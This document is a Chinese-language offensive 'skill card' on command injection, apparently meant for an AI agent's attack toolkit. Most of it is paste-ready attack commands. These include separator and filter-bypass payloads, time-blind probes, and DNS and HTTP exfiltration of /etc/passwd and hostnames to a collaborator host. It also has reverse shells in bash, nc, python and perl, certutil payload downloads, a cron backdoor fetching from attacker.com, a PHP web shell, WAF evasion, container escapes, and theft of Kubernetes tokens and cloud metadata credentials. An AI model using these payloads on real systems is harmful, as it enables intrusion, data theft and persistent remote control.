---
name: command-injection
aliases: ["ping那里能塞命令吗", "分号id看有没有回显", "图片转码能不能反连", "回显里冒出shnotfound", "压缩解压那功能捅命令"]
description: >-
  功能把用户输入当命令参数用的时候用这张。触发：ping/traceroute/nslookup 主机探测、图片转码与缩略图、
  压缩解压与备份（tar/zip/mysqldump）、文件重命名/移动/删除、PDF 转图、文档转码、`?url=` 拉取。
  信号：回显里冒出 `sh: 1: xxx: not found`、`/bin/sh:`、`'ping' 不是内部或外部命令`、
  输入 `;id` 页面多出一行 uid、输入 `;sleep 5` 页面卡 5 秒。
  产出：命令回显原文（uid/hostname 级）+ 一条能反连或能带外的通道。
  补充触发词：分号、;id、没回显、盲命令执行、OOB 命令。
tags: [command-injection, 命令注入, 分号, 盲命令执行]
group: inject
chain_stage: ④ 注入面·拿数据与执行
absorbed:
  - command-injection-testing（分隔符矩阵、编码绕、时间盲、带外、Windows 侧）
  - command-injection-methodology（功能点到 shell 的映射与清洗绕过）
version: 1.0.0
---

# 命令注入（分隔符 / 绕过滤 / 盲注带外）

## 一、触发信号

- 功能名就是命令的代理：`ping`/`traceroute`/`nslookup`/`dig`/`whois`、图片处理（`convert`、`ffmpeg`、`gm`）、压缩解压（`tar`、`unzip`、`rar`）、备份（`mysqldump`、`pg_dump`、`tar czf`）、文件操作（`mv`、`rename`、`rm`、`chmod`）、文档转换（`libreoffice`、`pandoc`、`gs`）、短信邮件发送、`?url=` 服务端拉取。
- 参数名直接暴露：`host` `ip` `domain` `addr` `url` `path` `file` `name` `src` `dst` `from` `to` `format` `quality` `size` `cmd`。
- 拼接痕迹：回显里出现 `sh -c`、`/bin/bash`、`C:\Windows\system32\`、`sh: 1: ...`。
- 报错文案：`sh: 1: xxx: not found`、`/bin/sh: 1: Syntax error: "(" unexpected`、`'xxx' 不是内部或外部命令`、`The system cannot find the path specified`、`/bin/sh: -c: line 0: unexpected EOF`。
- 行为：输入 `1.1.1.1;id` 多出 `uid=33(www-data)`；输入 `;sleep 5` 页面延迟；输入 `|whoami` 有输出；输入带空格被拦（≠ 不可注入，可能只是空格过滤）。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 命中任一条：① 回显里有**只有命令执行才产生**的系统标识（`uid=0(root) gid=0(root)`、`Linux <host> 5.`、`whoami` 出的机器名）；② 时间：baseline 中位数 T，`sleep 5` 三次 ≥ T+4.5 s，`sleep 0` ≤ T+1 s；③ OOB：`<COLLAB>` 上收到含 `$(hostname)`/`$(id -u)` 结果的 DNS 或 HTTP，换成另一个命令回传随之变 | 参数名 + 分隔符 + 回显原文/延迟数值 + 收包时间戳 |
| `unverified` | 只有 `xxx: not found` 类错误（可能本地就有 shell 调用但被过滤）；延迟只中一次；OOB 上没有对应 record | 记证伪方向 |
| `hint` | 参数被拒但与分隔符无关地报错；响应里有命令相关的报错文案但无执行证据 | 只进台账 |
| `false-positive` | 回显是我们输入的原值（页面反射 `1.1.1.1;id`）；`ping -c 4` 打不可达 IP 天然 4 s 造成的"延迟"；把本机 id 当成目标（见假阴性 §5.2） | 记排除原因 |

## 三、可直接粘贴的命令

### 3.0 基线（先看正常回显长什么样，再判反射）

```bash
curl -s -m 25 '<TARGET>/ping?host=127.0.0.1' -w '\n%{http_code} %{size_download} %{time_total}\n'
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;id' '<TARGET>/ping'
```

### 3.1 分隔符全家（一个一个打，别一次全塞）

```bash
for s in ';' '|' '||' '&' '&&' $'\n' '%0a' '%0d%0a' ';%20' '%3b'; do
  code=$(curl -s -o /tmp/ci_$RANDOM -m 20 -w '%{http_code}' --get --data-urlencode "host=127.0.0.1${s}id" '<TARGET>/ping')
  printf 'sep=%-8s code=%s\n' "$s" "$code"
done
# 命令替换（不依赖分隔符）
curl -s -m 20 --get --data-urlencode 'host=`id`' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=$(id)' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1`id`' '<TARGET>/ping'
# Windows：& | || && 与 %0a，cmd 里 ^ 转义
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1 & whoami' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1 | whoami' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1 %26 whoami' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1 & powershell -nop -c "whoami;hostname"' '<TARGET>/ping'
```

### 3.2 空格过滤绕：`${IFS}` / `$IFS$9` / 重定向 / base64

```bash
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1;cat${IFS}/etc/passwd' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1;cat$IFS$9/etc/passwd' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1;cat</etc/passwd' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1;{cat,/etc/passwd}' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1;cat%09/etc/passwd' '<TARGET>/ping'
# 关键字被滤 → base64 解码执行
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1;echo${IFS}Y2F0IC9ldGMvcGFzc3dk|base64${IFS}-d|sh' '<TARGET>/ping'
# 引号/反斜杠断开关键字
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1;c""at /etc/passwd' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1;c\at /etc/passwd' '<TARGET>/ping'
# Windows 用 PowerShell -enc 绕关键字（UTF-16LE base64）
python3 -c "import base64;print(base64.b64encode('whoami;hostname'.encode('utf-16le')).decode())"
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1 & powershell -nop -w hidden -enc <B64>' '<TARGET>/ping'
```

### 3.3 时间盲（页面永远干净时唯一的判据）

```bash
for i in 1 2 3; do curl -s -o /dev/null -m 40 -w 'base   %{time_total}\n' '<TARGET>/ping?host=127.0.0.1'; done
curl -s -o /dev/null -m 40 -w 'sleep5 %{time_total}\n' --get --data-urlencode 'host=127.0.0.1;sleep 5' '<TARGET>/ping'
curl -s -o /dev/null -m 40 -w 'sleep0 %{time_total}\n' --get --data-urlencode 'host=127.0.0.1;sleep 0' '<TARGET>/ping'
# 条件延时 = 逐位盲读的原子
curl -s -o /dev/null -m 40 -w 'cond   %{time_total}\n' --get --data-urlencode 'host=127.0.0.1;if [ "$(id -u)" = "0" ]; then sleep 5; fi' '<TARGET>/ping'
curl -s -o /dev/null -m 40 -w 'val    %{time_total}\n' --get --data-urlencode 'host=127.0.0.1;sleep $(( $(id -u) + 4 ))' '<TARGET>/ping'
# Windows 无 sleep：ping -n 与 timeout
curl -s -o /dev/null -m 40 -w 'win5s  %{time_total}\n' --get --data-urlencode 'host=127.0.0.1 & ping -n 6 127.0.0.1 >nul' '<TARGET>/ping'
curl -s -o /dev/null -m 40 -w 'winto  %{time_total}\n' --get --data-urlencode 'host=127.0.0.1 & timeout /t 5 >nul' '<TARGET>/ping'
```

### 3.4 DNS 与 HTTP 带外（回显与时间都被掐时）

```bash
interactsh-client -v -o runs/oob-cmdi.log      # 取 <COLLAB>
python3 -m http.server 80 --directory /var/www &   # <VPS> 上的落点
tcpdump -ni any 'udp port 53 or tcp port 80'
# DNS（最稳，出网 53 通即可）
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;nslookup $(id|base64 -w0|tr -d =).<COLLAB>' '<TARGET>/ping'
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;dig `hostname`.a.<COLLAB>' '<TARGET>/ping'
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;ping -c1 $(whoami).<COLLAB>' '<TARGET>/ping'
# HTTP
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;curl -s http://<COLLAB>/$(id -u)' '<TARGET>/ping'
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;curl -s -d @/etc/passwd http://<COLLAB>/p' '<TARGET>/ping'
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;wget -qO- http://<COLLAB>/?h=$(hostname)' '<TARGET>/ping'
# Windows
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1 & nslookup %USERNAME%.<COLLAB>' '<TARGET>/ping'
curl -s -m 30 --get --data-urlencode 'host=127.0.0.1 & certutil -urlcache -split -f http://<COLLAB>/b.exe c:\b.exe' '<TARGET>/ping'
```

### 3.5 反连落地（确认之后再上）

```bash
nc -lvvp 9001
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;bash -c "bash -i >& /dev/tcp/<VPS>/9001 0>&1"' '<TARGET>/ping'
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;rm -f /tmp/.x;mkfifo /tmp/.x;cat /tmp/.x|/bin/sh -i 2>&1|nc <VPS> 9001 >/tmp/.x' '<TARGET>/ping'
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;python3 -c "import socket,subprocess,os;s=socket.socket();s.connect((\"<VPS>\",9001));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])"' '<TARGET>/ping'
curl -s -m 25 --get --data-urlencode 'host=127.0.0.1;perl -e "use Socket;$i=\"<VPS>\";$p=9001;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");"' '<TARGET>/ping'
```

### 3.6 二次入口（文件名 / EXIF / Header 污染）

```bash
# 上传文件名进命令
curl -s -m 30 -F 'file=@/tmp/a.jpg;filename=x;id.jpg' '<TARGET>/api/upload'
# EXIF 描述进 ImageMagick/ffmpeg 参数
exiftool -ImageDescription='$(id)' /tmp/a.jpg && curl -s -m 30 -F 'file=@/tmp/a.jpg' '<TARGET>/api/thumb'
# Host / X-Forwarded-For 进命令（备份脚本、日志切割）
curl -s -m 20 '<TARGET>/api/status' -H 'X-Forwarded-For: 127.0.0.1;id'
# 解压参数注入：文件名里带 tar 参数（--checkpoint-action）
curl -s -m 30 -F 'file=@/tmp/evil.tar.gz' '<TARGET>/api/import/unzip'
```

### 补充：command-injection-testing 的可执行细节

**按 sink 反查代码（白盒/源码泄露时最快的一条路）**

- PHP：`system/exec/passthru/shell_exec/popen/proc_open/pcntl_exec`、反引号、`preg_replace` 带 `/e`（PHP<7）、`eval/assert`、`call_user_func` + `array_map/array_filter/usort`
- Python：`os.system/os.popen/os.exec*/subprocess.*(shell=True)`、`commands.getoutput`（py2）、`eval/exec`、`pickle.loads`、`yaml.load`
- Java：`Runtime.getRuntime().exec`、`ProcessBuilder().start()`、`ScriptEngine.eval`、`GroovyShell.evaluate`、`OGNL.getValue`、`SpEL Expression.getValue`、`MVEL.eval`、`ObjectInputStream.readObject`
- Node：`child_process.exec/execSync`、`spawn(...,{shell:true})`、`eval`、`vm.runInThisContext`、`Function()`；C#：`Process.Start`、`DataBinder.Eval`、`BinaryFormatter`；Go：`exec.Command("/bin/sh","-c",input)`

**闭引号后注入（参数被拼进带引号的命令行/模板时必须先闭合）**

```bash
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1";id; #' '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode "host=127.0.0.1';id; #" '<TARGET>/ping'
curl -s -m 20 --get --data-urlencode 'host=127.0.0.1";id; /*' '<TARGET>/ping'
```

**本卡 §3.2 之外还缺的绕过变体（一条条补进来）**

```bash
cat<>/etc/passwd                       # 无空格重定向
IFS=,;cat,/etc/passwd                  # 重定义 IFS 为逗号
a=c;b=at;$a$b /etc/passwd              # 变量拼接成命令名
c${x}at${x}/etc${x}passwd              # 未定义变量=空串，断开关键字
cat${HOME:0:1}etc${HOME:0:1}passwd      # ${HOME:0:1} 构造 "/"（过滤 / 时）
$'\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'   # ANSI-C quoting
/???/??t /???/??ss??                   # 通配符：/bin/cat /etc/passwd
printf '\143\141\164\40\57\145\164\143\57\160\141\163\163\167\144'|sh   # 八进制
xxd -r -p <<< 636174202f6574632f706173737764 | sh                       # hex
cat /bin/c?t /etc/pa??wd               # ? 与 [] 通配
```

- Windows 侧另有三类：环境变量截取出空格/斜杠（`%PROGRAMFILES:~10,-17%`、`%TEMP:~-3,1%`）、`%COMSPEC% /c whoami`、短文件名 `C:\PROGRA~1\`；`%1a`（EOF）在部分批处理上下文等同换行。
- 命令被替换也行：`cat→more/less/head/tail/nl/od -c/sed ''/awk 1/strings/rev`、`ls→dir/find/echo *`、`id→whoami`、`curl→nc/bash /dev/tcp/php -r/python -c/perl -e`。

**WAF 在流量层时的四招（本卡没写）**：POST body 替代 GET 参数（WAF 常只查 query）；`Content-Type: multipart/form-data`（部分 WAF 不解析 body）；`Transfer-Encoding: chunked` 分块绕过内容检测；HPP `?ip=127.0.0.1&ip=;id`（WAF 取第一个、后端取第二个）；超长前缀填充 5000 字节（WAF 只查前 N 字节）。

**长度限制**：分段写文件再执行——`;>a` → `;echo -n "bash -i >&" >>a` → `;echo -n " /dev/tcp/<VPS>/" >>a` → `;echo "9001 0>&1" >>a` → `;sh a`。

**命令函数被禁（PHP `disable_functions`）的替代执行面**：`pcntl_exec`、`imap_open("/bin/bash -c 'id|...'","","")`、`imap_mail`、`mb_send_mail` 第 5 参、`dl()` 加载自编扩展、`putenv("LD_PRELOAD=/tmp/evil.so")` + `mail()`/`error_log(...,1)`、Apache `mod_cgi` + 可写 `.htaccess`（`Options +ExecCGI` + `AddHandler cgi-script .xxx`）、PHP7.4+ `FFI::cdef("int system(const char *)","libc.so.6")`、Windows `new COM("WScript.Shell")`、ShellShock `putenv("HTTP_X=() { :; }; id")`。
沙箱侧：Python `().__class__.__base__.__subclasses__()` 找 `os._wrap_close`，或 `getattr(__import__('os'),'system')('id')`；Java `new ScriptEngineManager().getEngineByName("js").eval(...)`、`@java.lang.Runtime@getRuntime().exec('id')`（OGNL）、`T(java.lang.Runtime).getRuntime().exec('id')`（SpEL）、Groovy `"id".execute()`。

**工具参数（省得每次查）**

```bash
commix -u 'https://<TARGET>/ping?ip=127.0.0.1' -p ip --technique=tc --os-shell
commix -u 'https://<TARGET>/ping' --data='ip=127.0.0.1' --cookie='PHPSESSID=x' --skip-heuristic --current-user --is-root --sysinfo
commix -u 'https://<TARGET>/ping?ip=1' --reverse-tcp --ip=<VPS> --port 9001
bashfuscator -c "cat /etc/passwd" -t 1        # -t 混淆级别, -s 编码层数；-c 里放要混淆的命令
```

**容器/云侧顺手一起看**：`docker.sock` 可写 → `docker run -v /:/host --rm -it alpine chroot /host /bin/sh`；privileged → `nsenter --target 1 --mount --uts --ipc --net --pid`；K8s → `curl -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" https://kubernetes/api/v1/namespaces/default/pods --insecure`；云元数据 → `curl http://169.254.169.254/latest/meta-data/iam/security-credentials/`（另见 `cloud-iam-privesc`）。

> 原脚本与字典仍在 hermes-skills/security/command-injection-testing/references/ 下，未移动。

### 补充：offensive-rce 的可执行细节

> 源卡 `hermes-skills/security/offensive-rce/SKILL.md`（26895 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Chaining and Escalation**

```bash
# Overwrite SSH authorized_keys
PUT /upload?path=../../.ssh/authorized_keys

# Overwrite cron job
PUT /upload?path=../../etc/cron.d/backdoor
Content: * * * * * root curl http://attacker.com/shell.sh | bash

# Overwrite bash profile
PUT /upload?path=../../.bashrc

# Overwrite PHP auto-prepend
PUT /upload?path=../../.user.ini
Content: auto_prepend_file=/tmp/shell.php
```

**Hunt**

```bash
# Basic injection
; whoami
| whoami
|| whoami
& whoami
&& whoami
`whoami`
$(whoami)

# Time-based detection
; sleep 10
| sleep 10 &
|| ping -c 10 127.0.0.1
```

**Vulnerabilities**

```php
# Minimal shell
<?php system($_GET['c']); ?>

# Bypass extension filters
shell.php.jpg
shell.php%00.jpg     # Null byte (PHP <5.3)
shell.php%0a.jpg     # Newline
shell.php.....       # Multiple dots
shell.pHp            # Case variation
shell.php%20         # Trailing space
shell.php::$DATA     # Windows NTFS ADS
shell.php/           # Trailing slash (IIS)

# Content-Type manipulation
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| Linux 回显 | 反连 + 稳定通道 | `shell-handler` → `tunnel-c2` |
| 只有 DNS 出网 | DNS 通道搬指令与结果 | `c2-infra`（DNS 段） |
| Windows 命令执行 | PowerShell 会话 / Sliver / CS | `c2-infra` |
| 命令执行 + Web 目录可写 | 冰蝎/哥斯拉马 | `webshell-toolkit` |
| www-data 权限 | sudo/SUID/内核/容器逃逸 | `postexp/host-post-exploit` |
| 只能时间盲一位位读 | 只读凭据关键行，别搬文件 | 转 OOB 再搬 |

## 五、常见假阴性（这几条最常见）

1. **`;` 被滤就判死**：`&`、`&&`、`||`、`%0a`、`%0d%0a`、反引号、`$()` 六个通道常常只放行一个。
2. **本机执行了却被当成目标执行**：在 `bash` 里用双引号写 `"host=$(id)"`，`$(id)` 会先被**本机**展开，回显里的 uid 是本机的。必须用单引号或 `--data-urlencode`（本卡所有命令都按这个写）。
3. **`ping` 本身慢**：`ping -c 4` 打不可达地址天然 4 s，跟 `sleep` 混在一起误判；先跑 `127.0.0.1` 基线。
4. **无回显 ≠ 没注入**：功能把 stdout 重定向进日志文件，页面永远干净；用时间盲与 OOB 判，不要用回显判。
5. **空格一个变体测不过就放弃**：`${IFS}`、`$IFS$9`、`%09`、`<` 重定向、`{cmd,arg}` 五条都要试。
6. **busybox 精简镜像**：没有 `id`/`whoami`，回 `id: not found` 被读成"注入失败"；改用 `echo`、`uname -a`、`cat /proc/self/status`。
7. **`&` 被前端切掉**：form body 里 `&` 是参数分隔符，`%26` 也常被二次切分；换 POST JSON 或 `|`。

## 六、清理与留痕

- 删落地物：`rm -f /tmp/.x /tmp/a /tmp/ci_*`、`del c:\b.exe`；杀掉反连进程并确认监听侧无连接。
- 还原可能被改的配置：`crontab -l` 里若有 payload 行删掉；服务计划任务/启动项还原。
- 停掉 `<VPS>` 上临时起的 `http.server`/`interactsh`。
- 留痕 `runs/<ts>-cmdi-<host>.md`：参数名、生效分隔符、命令原文与回显原文、baseline/`sleep5`/`sleep0` 三次数值、`<COLLAB>` record 时间与来源 IP。

## 七、与相邻卡的分工

本卡负责"从注入点到命令执行做实"。拿到执行后要稳定通道归 `tunnel-c2`，要长期控制归 `c2-infra`；上传点的类型/后缀绕过（不含命令拼接）归 `upload-to-execution-lastmile`；表达式与模板触发的执行归 `ssti` / `expression-language`；反序列化触发的执行归 `deserialization-java` / `deserialization-other`；只判有没有洞归 `vuln-scan`。
